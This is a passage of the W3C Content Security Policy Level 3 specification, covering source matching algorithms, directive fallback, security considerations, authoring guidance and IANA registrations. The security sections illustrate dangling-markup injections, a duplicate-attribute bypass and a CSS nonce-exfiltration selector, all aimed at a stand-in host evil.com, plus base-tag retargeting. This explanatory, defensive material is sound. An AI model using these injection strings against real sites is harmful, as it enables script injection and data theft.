More formally, two ASCII strings A and B are said to `scheme-part` match if the following algorithm returns "`Matches`":

-
If one of the following is true, return "`Matches`":

-
A is an ASCII case-insensitive match for B.

-
A is an ASCII case-insensitive match for "`http`", and B is an ASCII case-insensitive match for "`https`".

-
A is an ASCII case-insensitive match for "`ws`", and B is an ASCII case-insensitive match for "`wss`", "`http`", or "`https`".

-
A is an ASCII case-insensitive match for "`wss`", and B is an ASCII case-insensitive match for "`https`".

-
Return "`Does Not Match`".

6.7.2.10.  `host-part` matching
An ASCII string `host-part` matches a host if a CSP source expression that contained the first as a `host-part` could potentially match the latter. For example, we say that "www.example.com" host-part matches "www.example.com".

More formally, ASCII string pattern and host host are said to `host-part` match if the following algorithm returns "`Matches`":

Note: The matching relation is asymmetric. That is, pattern matching host does not mean that host will match pattern. For example, `*.example.com` `host-part` matches `www.example.com`, but `www.example.com` does not `host-part` match `*.example.com`.

Note: A future version of this specification may allow literal IPv6 and IPv4 addresses, depending on usage and demand. Given the weak security properties of IP addresses in relation to named hosts, however, authors are encouraged to prefer the latter whenever possible.

-
If host is not a domain, return "`Does Not Match`".

-
If pattern is "`*`", return "`Matches`".

-
If pattern starts with "`*.`":

-
Let remaining be pattern with the leading U+002A (`*`) removed and ASCII lowercased.

-
If host to ASCII lowercase ends with remaining, then return "`Matches`".

-
Return "`Does Not Match`".

-
If pattern is not an ASCII case-insensitive match for host, return "`Does Not Match`".

-
Return "`Matches`".

6.7.2.11.  `port-part` matching
An ASCII string or null input `port-part` matches URL url if a CSP source expression that contained the first as a `port-part` could potentially match a URL containing the latter’s port and scheme. For example, "80" `port-part` matches matches http://example.com.

-
Assert: input is null, "*", or a sequence of one or more ASCII digits.

-
If input is equal to "*", return "`Matches`".

-
Let normalizedInput be null if input null; otherwise input interpreted as decimal number.

-
If normalizedInput equals url’s port, return "`Matches`".

-
If url’s port is null:

-
Let defaultPort be the default port for url’s scheme.

-
If normalizedInput equals defaultPort, return "`Matches`".

-
Return "`Does Not Match`".

6.7.2.12.  `path-part` matching
An ASCII string path A `path-part` matches another ASCII string path B if a CSP source expression that contained the first as a `path-part` could potentially match a URL containing the latter as a path. For example, we say that "/subdirectory/" `path-part` matches "/subdirectory/file".

Note: The matching relation is asymmetric. That is, path A matching path B does not mean that path B will match path A.

-
If path A is the empty string, return "`Matches`".

-
If path A consists of one character that is equal to the U+002F SOLIDUS character (`/`) and path B is the empty string, return "`Matches`".

-
Let exact match be `false` if the final character of path A is the U+002F SOLIDUS character (`/`), and `true` otherwise.

-
Let path list A and path list B be the result of strictly splitting path A and path B respectively on the U+002F SOLIDUS character (`/`).

-
If path list A has more items than path list B, return "`Does Not Match`".

-
If exact match is `true`, and path list A does not have the same number of items as path list B, return "`Does Not Match`".

-
If exact match is `false`:

-
Assert: the final item in path list A is the empty string.

-
Remove the final item from path list A.

-
For each piece A of path list A:

-
Let piece B be the next item in path list B.

-
Let decoded piece A be the percent-decoding of piece A.

-
Let decoded piece B be the percent-decoding of piece B.

-
If decoded piece A is not decoded piece B, return "`Does Not Match`".

-
Return "`Matches`".


#### 6.7.3. Element Matching Algorithms

6.7.3.1.  Is element nonceable?
Given an `Element` element, this algorithm returns "`Nonceable`" if a `nonce-source` expression can match the element (as discussed in § 7.2 Nonce Hijacking), and "`Not Nonceable`" if such expressions should not be applied.

-
If element does not have an attribute named "`nonce`", return "`Not Nonceable`".

-
If element is a `script` element, then for each attribute of element’s attribute list:

-
If attribute’s name contains an ASCII case-insensitive match for "`<link`", "`<script`", or "`<style`", return "`Not Nonceable`".

-
If attribute’s value contains an ASCII case-insensitive match for "`<link`", "`<script`", or "`<style`", return "`Not Nonceable`".

-
If element had a duplicate-attribute parse error during tokenization, return "`Not Nonceable`".

 We need some sort of hook in HTML to record this error if we’re planning on using it here. [whatwg/html Issue #3257]

-
Return "`Nonceable`".

 This processing is meant to mitigate the risk of dangling markup attacks that steal the nonce from an existing element in order to load injected script. It is fairly expensive, however, as it requires that we walk through all attributes and their values in order to determine whether the script should execute. Here, we try to minimize the impact by doing this check only for `script` elements when a nonce is present, but we should probably consider this algorithm as "at risk" until we know its impact. [w3c/webappsec-csp Issue #98]

6.7.3.2.  Does a source list allow all inline behavior for type?
A source list allows all inline behavior of a given type if it contains the `keyword-source` expression `'unsafe-inline'`, and does not override that expression as described in the following algorithm:

Given a source list list and a string type, the following algorithm returns "`Allows`" if all inline content of a given type is allowed and "`Does Not Allow`" otherwise.

-
Let allow all inline be `false`.

-
For each expression of list:

-
If expression matches the `nonce-source` or `hash-source` grammar, return "`Does Not Allow`".

-
If type is "`script`", "`script attribute`" or "`navigation`" and expression matches the keyword-source "`'strict-dynamic'`", return "`Does Not Allow`".

Note: `'strict-dynamic'` only applies to scripts, not other resource types. Usage is explained in more detail in § 8.2 Usage of "'strict-dynamic'".

-
If expression is an ASCII case-insensitive match for the `keyword-source` "`'unsafe-inline'`", set allow all inline to `true`.

-
If allow all inline is `true`, return "`Allows`". Otherwise, return "`Does Not Allow`".

  Source lists that allow all inline behavior:

```
'unsafe-inline' http://a.com http://b.com
'unsafe-inline'

```


Source lists that do not allow all inline behavior due to the presence of nonces and/or hashes, or absence of '`unsafe-inline`':


```
'sha512-321cba' 'nonce-abc'
http://example.com 'unsafe-inline' 'nonce-abc'

```


Source lists that do not allow all inline behavior when type is '`script`' or '`script attribute`' due to the presence of '`strict-dynamic`', but allow all inline behavior otherwise:


```
'unsafe-inline' 'strict-dynamic'
http://example.com 'strict-dynamic' 'unsafe-inline'

```


6.7.3.3.  Does element match source list for type and source?
Given an `Element` element, a source list list, a string type, and a string source, this algorithm returns "`Matches`" or "`Does Not Match`".

Note: Regardless of the encoding of the document, source will be converted to `UTF-8` before applying any hashing algorithms.

-
If § 6.7.3.2 Does a source list allow all inline behavior for type? returns "`Allows`" given list and type, return "`Matches`".

-
If type is "`script`" or "`style`", and § 6.7.3.1 Is element nonceable? returns "`Nonceable`" when executed upon element:

-
For each expression of list:

-
If expression matches the `nonce-source` grammar, and element has a `nonce` attribute whose value is expression’s `base64-value` part, return "`Matches`".

Note: Nonces only apply to inline `script` and inline `style`, not to attributes of either element or to `javascript:` navigations.

-
Let unsafe-hashes flag be `false`.

-
For each expression of list:

-
If expression is an ASCII case-insensitive match for the `keyword-source` "`'unsafe-hashes'`", set unsafe-hashes flag to `true`. Break out of the loop.

-
If type is "`script`" or "`style`", or unsafe-hashes flag is `true`:

-
Set source to the result of executing UTF-8 encode on the result of executing JavaScript string converting on source.

-
For each expression of list:

-
If expression is the "`'strict-dynamic'`" keyword-source:

-
If type is "`script`", and element is not parser-inserted, return "`Matches`".

-
If expression matches the `hash-source` grammar:

-
Let algorithm be null.

-
If expression’s `hash-algorithm` part is an ASCII case-insensitive match for "sha256", set algorithm to SHA-256.

-
If expression’s `hash-algorithm` part is an ASCII case-insensitive match for "sha384", set algorithm to SHA-384.

-
If expression’s `hash-algorithm` part is an ASCII case-insensitive match for "sha512", set algorithm to SHA-512.

-
If algorithm is not null:

-
Let actual be the result of base64 encoding the result of applying algorithm to source.

-
Let expected be expression’s `base64-value` part, with all '`-`' characters replaced with '`+`', and all '`_`' characters replaced with '`/`'.

Note: This replacement normalizes hashes expressed in base64url encoding into base64 encoding for matching.

-
If actual is identical to expected, return "`Matches`".

Note: Hashes apply to inline `script` and inline `style`. If the "`'unsafe-hashes'`" source expression is present, they will also apply to event handlers, style attributes and `javascript:` navigations.

-
Return "`Does Not Match`".


### 6.8. Directive Algorithms


#### 6.8.1.  Get the effective directive for request

Each fetch directive controls a specific destination of request. Given a request request, the following algorithm returns either null or the name of the request’s effective directive:

-
If request’s initiator is "`prefetch`" or "`prerender`", return `default-src`.

-
Switch on request’s destination, and execute the associated steps:

the empty string

-
Return `connect-src`.

"`manifest`"

-
Return `manifest-src`.

"`object`"
"`embed`"

-
Return `object-src`.

"`frame`"
"`iframe`"

-
Return `frame-src`.

"`audio`"
"`track`"
"`video`"

-
Return `media-src`.

"`font`"

-
Return `font-src`.

"`image`"

-
Return `img-src`.

"`style`"

-
Return `style-src-elem`.

"`script`"
"`xslt`"
"`audioworklet`"
"`paintworklet`"

-
Return `script-src-elem`.

"`serviceworker`"
"`sharedworker`"
"`worker`"

-
Return `worker-src`.

"`json`"
"`text`"
"`webidentity`"

-
Return `connect-src`.

"`report`"

-
Return null.

-
Return `connect-src`.

Note: The algorithm returns `connect-src` as a default fallback. This is intended for new fetch destinations that are added and which don’t explicitly fall into one of the other categories.


#### 6.8.2.  Get the effective directive for inline checks

Given a string type, this algorithm returns the name of the effective directive.

Note: While the effective directive is only defined for requests, in this algorithm it is used similarly to mean the directive that is most relevant to a particular type of inline check.

-
Switch on type:

"`script`"
"`navigation`"

-
Return `script-src-elem`.

"`script attribute`"

-
Return `script-src-attr`.

"`style`"

-
Return `style-src-elem`.

"`style attribute`"

-
Return `style-src-attr`.

-
Return null.


#### 6.8.3.  Get fetch directive fallback list

Will return an ordered set of the fallback directives for a specific directive. The returned ordered set is sorted from most relevant to least relevant and it includes the effective directive itself.

Given a string directive name:

-
Switch on directive name:

"`script-src-elem`"

-
Return `<< "script-src-elem", "script-src", "default-src" >>`.

"`script-src-attr`"

-
Return `<< "script-src-attr", "script-src", "default-src" >>`.

"`style-src-elem`"

-
Return `<< "style-src-elem", "style-src", "default-src" >>`.

"`style-src-attr`"

-
Return `<< "style-src-attr", "style-src", "default-src" >>`.

"`worker-src`"

-
Return `<< "worker-src", "child-src", "script-src", "default-src" >>`.

"`connect-src`"

-
Return `<< "connect-src", "default-src" >>`.

"`manifest-src`"

-
Return `<< "manifest-src", "default-src" >>`.

"`object-src`"

-
Return `<< "object-src", "default-src" >>`.

"`frame-src`"

-
Return `<< "frame-src", "child-src", "default-src" >>`.

"`media-src`"

-
Return `<< "media-src", "default-src" >>`.

"`font-src`"

-
Return `<< "font-src", "default-src" >>`.

"`img-src`"

-
Return `<< "img-src", "default-src" >>`.

-
Return `<< >>`.


#### 6.8.4.  Should fetch directive execute

This algorithm is used for fetch directives to decide whether a directive should execute or defer to a different directive that is better suited. For example: if the effective directive name is `worker-src` (meaning that we are currently checking a worker request), a `default-src` directive should not execute if a `worker-src` or `script-src` directive exists.

Given a string effective directive name, a string directive name and a policy policy:

-
Let directive fallback list be the result of executing § 6.8.3 Get fetch directive fallback list on effective directive name.

-
For each fallback directive of directive fallback list:

-
If directive name is fallback directive, Return "`Yes`".

-
If policy contains a directive whose name is fallback directive, Return "`No`".

-
Return "`No`".


## 7. Security and Privacy Considerations


### 7.1. Nonce Reuse

Nonces override the other restrictions present in the directive in which they’re delivered. It is critical, then, that they remain unguessable, as bypassing a resource’s policy is otherwise trivial.

If a server delivers a nonce-source expression as part of a policy, the server MUST generate a unique value each time it transmits a policy. The generated value SHOULD be at least 128 bits long (before encoding), and SHOULD be generated via a cryptographically secure random number generator in order to ensure that the value is difficult for an attacker to predict.

Note: Using a nonce to allow inline script or style is less secure than not using a nonce, as nonces override the restrictions in the directive in which they are present. An attacker who can gain access to the nonce can execute whatever script they like, whenever they like. That said, nonces provide a substantial improvement over 'unsafe-inline' when layering a content security policy on top of old code. When considering 'unsafe-inline', authors are encouraged to consider nonces (or hashes) instead.


### 7.2. Nonce Hijacking


#### 7.2.1. Dangling markup attacks

Dangling markup attacks such as those discussed in [FILEDESCRIPTOR-2015] can be used to repurpose a page’s legitimate nonces for injections. For example, given an injection point before a `script` element:


```
<p>Hello, [INJECTION POINT]
  <script nonce=abc src=/good.js></script>
</p>

```


If an attacker injects the string "`<script src='https://evil.com/evil.js'`", then the browser will receive the following:


```
<p>Hello, <script src='https://evil.com/evil.js'
  <script nonce=abc src=/good.js></script>
</p>

```


It will then parse that code, ending up with a `script` element with a `src` attribute pointing to a malicious payload, an attribute named "`<script`", and a `nonce` attribute (while the second `src` attribute is helpfully discarded as duplicate by the parser).

The § 6.7.3.1 Is element nonceable? algorithm attempts to mitigate this specific attack by walking through `script` or `style` element attributes, looking for the string "`<script`" or "`<style`" in their names or values.

User-agents must pay particular attention when implementing this algorithm to not ignore duplicate attributes. If an element has a duplicate attribute any instance of the attribute after the first one is ignored but in the § 6.7.3.1 Is element nonceable? algorithm, all attributes including the duplicate ones need to be checked.

 Currently the HTML spec’s parsing algorithm removes this information before the § 6.7.3.1 Is element nonceable? algorithm can be run which makes it impossible to actually detect duplicate attributes. [whatwg/html Issue #3257]

For the following example page:


```
Hello, [INJECTION POINT]
<script nonce=abc src=/good.js></script>

```


The following injected string will use a duplicate attribute to attempt to bypass the § 6.7.3.1 Is element nonceable? algorithm check:


```
Hello, <script src='https://evil.com/evil.js' x="" x=
<script nonce="abcd" src=/good.js></script>

```


#### 7.2.2. Nonce exfiltration via content attributes

Some attacks on CSP rely on the ability to exfiltrate nonce data via various mechanisms that can read content attributes. CSS selectors are the best example: through clever use of prefix/postfix text matching selectors values can be sent out to an attacker’s server for reuse. Example:


```
script[nonce=a] { background: url("https://evil.com/nonce?a");}

```


The `nonce` section talks about mitigating these types of attacks by hiding the nonce from the element’s content attribute and moving it into an internal slot. This is done to ensure that the `nonce` value is exposed to scripts but not any other non-script channels.


### 7.3. Nonce Retargeting

Nonces bypass host-source expressions, enabling developers to load code from any origin. This, generally, is fine, and desirable from the developer’s perspective. However, if an attacker can inject a `base` element, then an otherwise safe page can be subverted when relative URLs are resolved. That is, on `https://example.com/` the following code will load `https://example.com/good.js`:


```
<script nonce=abc src=/good.js></script>

```


However, the following will load `https://evil.com/good.js`:


```
<base href="https://evil.com">
<script nonce=abc src=/good.js></script>

```


To mitigate this risk, it is advisable to set an explicit `base` element on every page, or to limit the ability of an attacker to inject their own `base` element by setting a `base-uri` directive in your page’s policy. For example, `base-uri 'none'`.


### 7.4. CSS Parsing

The style-src directive restricts the locations from which the protected resource can load styles. However, if the user agent uses a lax CSS parsing algorithm, an attacker might be able to trick the user agent into accepting malicious "stylesheets" hosted by an otherwise trustworthy origin.

These attacks are similar to the CSS cross-origin data leakage attack described by Chris Evans in 2009 [CSS-ABUSE]. User agents SHOULD defend against both attacks using the same mechanism: stricter CSS parsing rules for style sheets with improper MIME types.


### 7.5. Violation Reports

The violation reporting mechanism in this document has been designed to mitigate the risk that a malicious web site could use violation reports to probe the behavior of other servers. For example, consider a malicious web site that allows `https://example.com` as a source of images. If the malicious site attempts to load `https://example.com/login` as an image, and the `example.com` server redirects to an identity provider (e.g. `identityprovider.example.net`), CSP will block the request. If violation reports contained the full blocked URL, the violation report might contain sensitive information contained in the redirected URL, such as session identifiers or purported identities. For this reason, the user agent includes only the URL of the original request, not the redirect target.

Note also that violation reports should be considered attacker-controlled data. Developers who wish to collect violation reports in a dashboard or similar service should be careful to properly escape their content before rendering it (and should probably themselves use CSP to further mitigate the risk of injection). This is especially true for the "`script-sample`" property of violation reports, and the `sample` property of `SecurityPolicyViolationEvent`, which are both completely attacker-controlled strings.


### 7.6. Paths and Redirects

To avoid leaking path information cross-origin (as discussed in Egor Homakov’s Using Content-Security-Policy for Evil), the matching algorithm ignores the path component of a source expression if the resource being loaded is the result of a redirect. For example, given a page with an active policy of `img-src example.com example.org/path`:

-
Directly loading `https://example.org/not-path` would fail, as it doesn’t match the policy.

-
Directly loading `https://example.com/redirector` would pass, as it matches `example.com`.

-
Assuming that `https://example.com/redirector` delivered a redirect response pointing to `https://example.org/not-path`, the load would succeed, as the initial URL matches `example.com`, and the redirect target matches `example.org/path` if we ignore its path component.

This restriction reduces the granularity of a document’s policy when redirects are in play, a necessary compromise to avoid brute-forced information leaks of this type.

The relatively long thread "Remove paths from CSP?" from public-webappsec@w3.org has more detailed discussion around alternate proposals.


### 7.7. Secure Upgrades

To mitigate one variant of history-scanning attacks like Yan Zhu’s Sniffly, CSP will not allow pages to lock themselves into insecure URLs via policies like `script-src http://example.com`. As described in § 6.7.2.9 scheme-part matching, the scheme portion of a source expression will always allow upgrading to a secure variant.


### 7.8.  CSP Inheriting to avoid bypasses

Documents loaded from local schemes will inherit a copy of the policies in the source document. The goal is to ensure that a page can’t bypass its policy by embedding a frame or opening a new window containing content that is entirely under its control (`srcdoc` documents, `blob:` or `data:` URLs, `about:blank` documents that can be manipulated via `document.write()`, etc).

  If this would not happen a page could execute inline scripts even without `unsafe-inline` in the page’s execution context by simply embedding a `srcdoc` `iframe`.

```
<iframe srcdoc="<script>alert(1);</script>"></iframe>

```


Note that we create a copy of the CSP list which means that the new `Document`’s CSP list is a snapshot of the relevant policies at its creation time. Modifications in the CSP list of the new `Document` won’t affect the source `Document`’s CSP list or vice-versa.

  In the example below the image inside the iframe will not load because it is blocked by the policy in the `meta` tag of the iframe. The image outside the iframe will load (assuming the main page policy does not block it) since the policy inserted in the iframe will not affect it.

```
<iframe srcdoc='<meta http-equiv="Content-Security-Policy" content="img-src example.com;">
                   <img src="not-example.com/image">'></iframe>

<img src="not-example.com/image">

```


## 8. Authoring Considerations


### 8.1.  The effect of multiple policies

This section is not normative.

The above sections note that when multiple policies are present, each must be enforced or reported, according to its type. An example will help clarify how that ought to work in practice. The behavior of an `XMLHttpRequest` might seem unclear given a site that, for whatever reason, delivered the following HTTP headers:


```
Content-Security-Policy: default-src 'self' http://example.com http://example.net;
                         connect-src 'none';
Content-Security-Policy: connect-src http://example.com/;
                         script-src http://example.com/

```


Is a connection to example.com allowed or not? The short answer is that the connection is not allowed. Enforcing both policies means that a potential connection would have to pass through both unscathed. Even though the second policy would allow this connection, the first policy contains `connect-src 'none'`, so its enforcement blocks the connection. The impact is that adding additional policies to the list of policies to enforce can only further restrict the capabilities of the protected resource.

To demonstrate that further, consider a script tag on this page. The first policy would lock scripts down to `'self'`, `http://example.com` and `http://example.net` via the `default-src` directive. The second, however, would only allow script from `http://example.com/`. Script will only load if it meets both policy’s criteria: in this case, the only origin that can match is `http://example.com`, as both policies allow it.


### 8.2.  Usage of "`'strict-dynamic'`"

This section is not normative.

Host- and path-based policies are tough to get right, especially on sprawling origins like CDNs. The solutions to Cure53’s H5SC Minichallenge 3: "Sh*t, it’s CSP!" [H5SC3] are good examples of the kinds of bypasses which such policies can enable, and though CSP is capable of mitigating these bypasses via exhaustive declaration of specific resources, those lists end up being brittle, awkward, and difficult to implement and maintain.

The "`'strict-dynamic'`" source expression aims to make Content Security Policy simpler to deploy for existing applications who have a high degree of confidence in the scripts they load directly, but low confidence in their ability to provide a reasonable list of resources to load up front.

If present in a `script-src` or `default-src` directive, it has two main effects:

-
host-source and scheme-source expressions, as well as the "`'unsafe-inline'`" and "`'self'` keyword-sources will be ignored when loading script.

hash-source and nonce-source expressions will be honored.

-
Script requests which are triggered by non-"parser-inserted" `script` elements are allowed.

The first change allows you to deploy "`'strict-dynamic'`" in a backwards compatible way, without requiring user-agent sniffing: the policy `'unsafe-inline' https: 'nonce-abcdefg' 'strict-dynamic'` will act like `'unsafe-inline' https:` in browsers that support CSP1, `https: 'nonce-DhcnhD3khTMePgXwdayK9BsMqXjhguVV'` in browsers that support CSP2, and `'nonce-DhcnhD3khTMePgXwdayK9BsMqXjhguVV' 'strict-dynamic'` in browsers that support CSP3.

The second allows scripts which are given access to the page via nonces or hashes to bring in their dependencies without adding them explicitly to the page’s policy.

  Suppose MegaCorp, Inc. deploys the following policy:

```
Content-Security-Policy: script-src 'nonce-DhcnhD3khTMePgXwdayK9BsMqXjhguVV' 'strict-dynamic'

```


And serves the following HTML with that policy active:


```
...
<script src="https://cdn.example.com/script.js" nonce="DhcnhD3khTMePgXwdayK9BsMqXjhguVV" ></script>
...

```


This will generate a request for `https://cdn.example.com/script.js`, which will not be blocked because of the matching `nonce` attribute.

If `script.js` contains the following code:


```
var s = document.createElement('script');
s.src = 'https://othercdn.not-example.net/dependency.js';
document.head.appendChild(s);

document.write('<scr' + 'ipt src="/sadness.js"></scr' + 'ipt>');

```


`dependency.js` will load, as the `script` element created by `createElement()` is not "parser-inserted".

`sadness.js` will not load, however, as `document.write()` produces `script` elements which are "parser-inserted".

Note: With 'strict-dynamic', scripts created at runtime will be allowed to execute. If the location of such a script can be controlled by an attacker, the policy will then allow the loading of arbitrary scripts. Developers that use 'strict-dynamic' in their policy should audit the uses of non-parser-inserted APIs and ensure that they are not invoked with potentially untrusted data. This includes applications or frameworks that tend to determine script locations at runtime.


### 8.3.  Usage of "`'unsafe-hashes'`"

This section is not normative.

Legacy websites and websites with legacy dependencies might find it difficult to entirely externalize event handlers. These sites could enable such handlers by allowing `'unsafe-inline'`, but that’s a big hammer with a lot of associated risk (and cannot be used in conjunction with nonces or hashes).

The "`'unsafe-hashes'`" source expression aims to make CSP deployment simpler and safer in these situations by allowing developers to enable specific handlers via hashes.

  MegaCorp, Inc. can’t quite get rid of the following HTML on anything resembling a reasonable schedule:

```
<button id="action" onclick="doSubmit()">

```


Rather than reducing security by specifying "`'unsafe-inline'`", they decide to use "`'unsafe-hashes'`" along with a hash source expression corresponding to `doSubmit()`, as follows:


```
Content-Security-Policy:  script-src 'unsafe-hashes' 'sha256-jzgBGA4UWFFmpOBq0JpdsySukE1FrEN5bUpoK8Z29fY='

```


The capabilities `'unsafe-hashes'` provides is useful for legacy sites, but should be avoided for modern sites. In particular, note that hashes allow a particular script to execute, but do not ensure that it executes in the way a developer intends. If an interesting capability is exposed as an inline event handler (say `<a onclick="transferAllMyMoney()">Transfer</a>`), then that script becomes available for an attacker to inject as `<script>transferAllMyMoney()</script>`. Developers should be careful to balance the risk of allowing specific scripts to execute against the deployment advantages that allowing inline event handlers might provide.


### 8.4.  Allowing external JavaScript via hashes

This section is not normative.

In [CSP2], hash source expressions could only match inlined script, but now that Subresource Integrity [SRI] is widely deployed, we can expand the scope to enable externalized JavaScript as well.

If multiple sets of integrity metadata are specified for a `script`, the request will match a policy’s hash-sources if and only if each item in a `script`’s integrity metadata matches the policy.

Note: The CSP spec specifies that the contents of an inline `script` element or event handler needs to be encoded using UTF-8 encode before computing its hash. [SRI] computes the hash on the raw resource that is being fetched instead. This means that it is possible for the hash needed to allow an inline script block to be different from the hash needed to allow an external script even if they have identical contents.

  MegaCorp, Inc. wishes to allow two specific scripts on a page in a way that ensures that the content matches their expectations. They do so by setting the following policy:

```
Content-Security-Policy: script-src 'sha256-abc123' 'sha512-321cba'

```


In the presence of that policy, the following `script` elements would be allowed to execute because they contain only integrity metadata that matches the policy:


```
<script integrity="sha256-abc123" ...></script>
<script integrity="sha512-321cba" ...></script>
<script integrity="sha256-abc123 sha512-321cba" ...></script>

```


While the following `script` elements would not execute because they contain valid metadata that does not match the policy (even though other metadata does match):


```
<script integrity="sha384-xyz789" ...></script>
<script integrity="sha384-xyz789 sha512-321cba" ...></script>
<script integrity="sha256-abc123 sha384-xyz789 sha512-321cba" ...></script>

```


Metadata that is not recognized (either because it’s entirely invalid, or because it specifies a not-yet-supported hashing algorithm) does not affect the behavior described here. That is, the following elements would be allowed to execute in the presence of the above policy, as the additional metadata is invalid and therefore wouldn’t allow a script whose content wasn’t listed explicitly in the policy to execute:


```
<script integrity="sha256-abc123 sha1024-abcd" ...></script>
<script integrity="sha512-321cba entirely-invalid" ...></script>
<script integrity="sha256-abc123 not-a-hash-at-all sha512-321cba" ...></script>

```


### 8.5.  Strict CSP

This section is not normative.

Deployment of an effective CSP against XSS is a challenge (as described in CSP Is Dead, Long Live CSP! [LONG-LIVE-CSP]). However, enforcing the following set of CSP directives has been identified as an effective and deployable mitigation against XSS.

-
script-src: Only use nonce source-expression and/or hash source-expression with the "'strict-dynamic'" keyword-source.

Note: While "'strict-dynamic'" allows ease of deployment (as described in § 8.2 Usage of "'strict-dynamic'"), it should be avoided when possible.

Note: For backwards compatibility, it is recommended to specify https: scheme-source with "'strict-dynamic'".

-
base-uri: Specify a value of either "'self'" or "'none'".

A CSP that meets the above criteria is called Strict CSP. Further details are discussed in [WEBDEV-STRICTCSP].

  The following are examples of Strict CSP:
Nonce-based Strict CSP:


```
Content-Security-Policy: script-src 'strict-dynamic' 'nonce-{RANDOM}'; base-uri 'self';

```


Hash-based Strict CSP:


```
Content-Security-Policy: script-src 'strict-dynamic' 'sha256-{HASHED_INLINE_SCRIPT}'; base-uri 'self';

```


### 8.6.  Exfiltration

This section is not normative.

Data exfiltration can occur when the contents of the request, such as the URL, contain information about the user or page that should be restricted and not shared.

Content Security Policy can mitigate data exfiltration if used to create allowlists of servers with which a page is allowed to communicate. Note that a policy which lacks the default-src directive cannot mitigate exfiltration, as there are kinds of requests that are not addressable through a more-specific directive (`prefetch`, for example). [HTML]

  In the following example, a policy with draconian restrictions on images, fonts, and scripts can still allow data exfiltration via other request types (`fetch()`, `prefetch`, etc): [HTML]

```
Content-Security-Policy: img-src 'none'; script-src 'none'; font-src 'none'

```


Supplementing this policy with `default-src 'none'` would improve the page’s robustness against this kind of attack.

  In the following example, the default-src directive appears to protect from exfiltration, however the img-src directive relaxes this restriction by using a wildcard, which allows data exfiltration to arbitrary endpoints. A policy’s exfiltration mitigation ability depends upon the least-restrictive directive allowlist:

```
Content-Security-Policy: default-src 'none'; img-src *

```


## 9. Implementation Considerations


### 9.1. Vendor-specific Extensions and Addons

Policy enforced on a resource SHOULD NOT interfere with the operation of user-agent features like addons, extensions, or bookmarklets. These kinds of features generally advance the user’s priority over page authors, as espoused in [HTML-DESIGN].

Moreover, applying CSP to these kinds of features produces a substantial amount of noise in violation reports, significantly reducing their value to developers.

Chrome, for example, excludes the `chrome-extension:` scheme from CSP checks, and does some work to ensure that extension-driven injections are allowed, regardless of a page’s policy.


## 10. IANA Considerations


### 10.1.  Directive Registry

The Content Security Policy Directive registry should be updated with the following directives and references [RFC7762]:

`base-uri`

This document (see § 6.3.1 base-uri)

`child-src`

This document (see § 6.1.1 child-src)

`connect-src`

This document (see § 6.1.2 connect-src)

`default-src`

This document (see § 6.1.3 default-src)

`font-src`

This document (see § 6.1.4 font-src)

`form-action`

This document (see § 6.4.1 form-action)

`frame-ancestors`

This document (see § 6.4.2 frame-ancestors)

`frame-src`

This document (see § 6.1.5 frame-src)

`img-src`

This document (see § 6.1.6 img-src)

`manifest-src`

This document (see § 6.1.7 manifest-src)

`media-src`

This document (see § 6.1.8 media-src)

`object-src`

This document (see § 6.1.9 object-src)

`report-uri`

This document (see § 6.5.1 report-uri)

`report-to`

This document (see § 6.5.2 report-to)

`sandbox`

This document (see § 6.3.2 sandbox)

`script-src`

This document (see § 6.1.10 script-src)

`script-src-attr`

This document (see § 6.1.12 script-src-attr)

`script-src-elem`

This document (see § 6.1.11 script-src-elem)

`style-src`

This document (see § 6.1.13 style-src)

`style-src-attr`

This document (see § 6.1.15 style-src-attr)

`style-src-elem`

This document (see § 6.1.14 style-src-elem)

`worker-src`

This document (see § 6.2.2 worker-src)


### 10.2.  Headers

The permanent message header field registry should be updated with the following registrations: [RFC3864]


#### 10.2.1. Content-Security-Policy

Header field name
Content-Security-Policy
Applicable protocol
http
Status
standard
Author/Change controller
W3C
Specification document
This specification (See § 3.1 The Content-Security-Policy HTTP Response Header Field)

#### 10.2.2. Content-Security-Policy-Report-Only

Header field name
Content-Security-Policy-Report-Only
Applicable protocol
http
Status
standard
Author/Change controller
W3C
Specification document
This specification (See § 3.2 The Content-Security-Policy-Report-Only HTTP Response Header Field)


## 11. Acknowledgements

Lots of people are awesome. For instance:

-
Mario and all of Cure53.

-
Artur Janc, Michele Spagnuolo, Lukas Weichselbaum, Jochen Eisinger, and the rest of Google’s CSP Cabal.


## Conformance


### Document conventions

Conformance requirements are expressed with a combination of descriptive assertions and RFC 2119 terminology. The key words “MUST”, “MUST NOT”, “REQUIRED”, “SHALL”, “SHALL NOT”, “SHOULD”, “SHOULD NOT”, “RECOMMENDED”, “MAY”, and “OPTIONAL” in the normative parts of this document are to be interpreted as described in RFC 2119. However, for readability, these words do not appear in all uppercase letters in this specification.

All of the text of this specification is normative except sections explicitly marked as non-normative, examples, and notes. [RFC2119]

Examples in this specification are introduced with the words “for example” or are set apart from the normative text with `class="example"`, like this:


This is an example of an informative example.

Informative notes begin with the word “Note” and are set apart from the normative text with `class="note"`, like this:

Note, this is an informative note.


### Conformant Algorithms

Requirements phrased in the imperative as part of algorithms (such as "strip any leading space characters" or "return false and abort these steps") are to be interpreted with the meaning of the key word ("must", "should", "may", etc) used in introducing the algorithm.

Conformance requirements phrased as algorithms or specific steps can be implemented in any manner, so long as the end result is equivalent. In particular, the algorithms defined in this specification are intended to be easy to understand and are not intended to be performant. Implementers are encouraged to optimize.


## Index


### Terms defined by this specification

- 'allow', in § 6.2.1
- allow all inline behavior, in § 6.7.3.2
- allows all inline behavior, in § 6.7.3.2
- ancestor-source, in § 6.4.2
- ancestor-source-list, in § 6.4.2
- base64-value, in § 2.3.1
- base-uri, in § 6.3.1
- 'block', in § 6.2.1
-  blockedURI
- attribute for SecurityPolicyViolationEvent, in § 5.1
- dict-member for SecurityPolicyViolationEventInit, in § 5.1
- blockedURL, in § 5
- child-src, in § 6.1.1
- column number, in § 2.4
-  columnNumber
- attribute for SecurityPolicyViolationEvent, in § 5.1
- dict-member for CSPViolationReportBody, in § 5
- dict-member for SecurityPolicyViolationEventInit, in § 5.1
- connect-src, in § 6.1.2
- constructor(type), in § 5.1
- constructor(type, eventInitDict), in § 5.1
- contains a header-delivered Content Security Policy, in § 2.2
- Content Security Policy, in § 1
- Content-Security-Policy, in § 3.1
- content security policy object, in § 2.2
- Content-Security-Policy-Report-Only, in § 3.2
- csp hash report, in § 5
- csp hash report body, in § 5
-  CSP list
- definition of, in § 2.2
- dfn for global object, in § 4.2
- csp violation report, in § 5
- CSPViolationReportBody, in § 5
- default-src, in § 6.1.3
- destination, in § 5
- directive-name, in § 2.3
- directives, in § 2.3
- directive set, in § 2.2
- directive-value, in § 2.3
-  disposition
- attribute for SecurityPolicyViolationEvent, in § 5.1
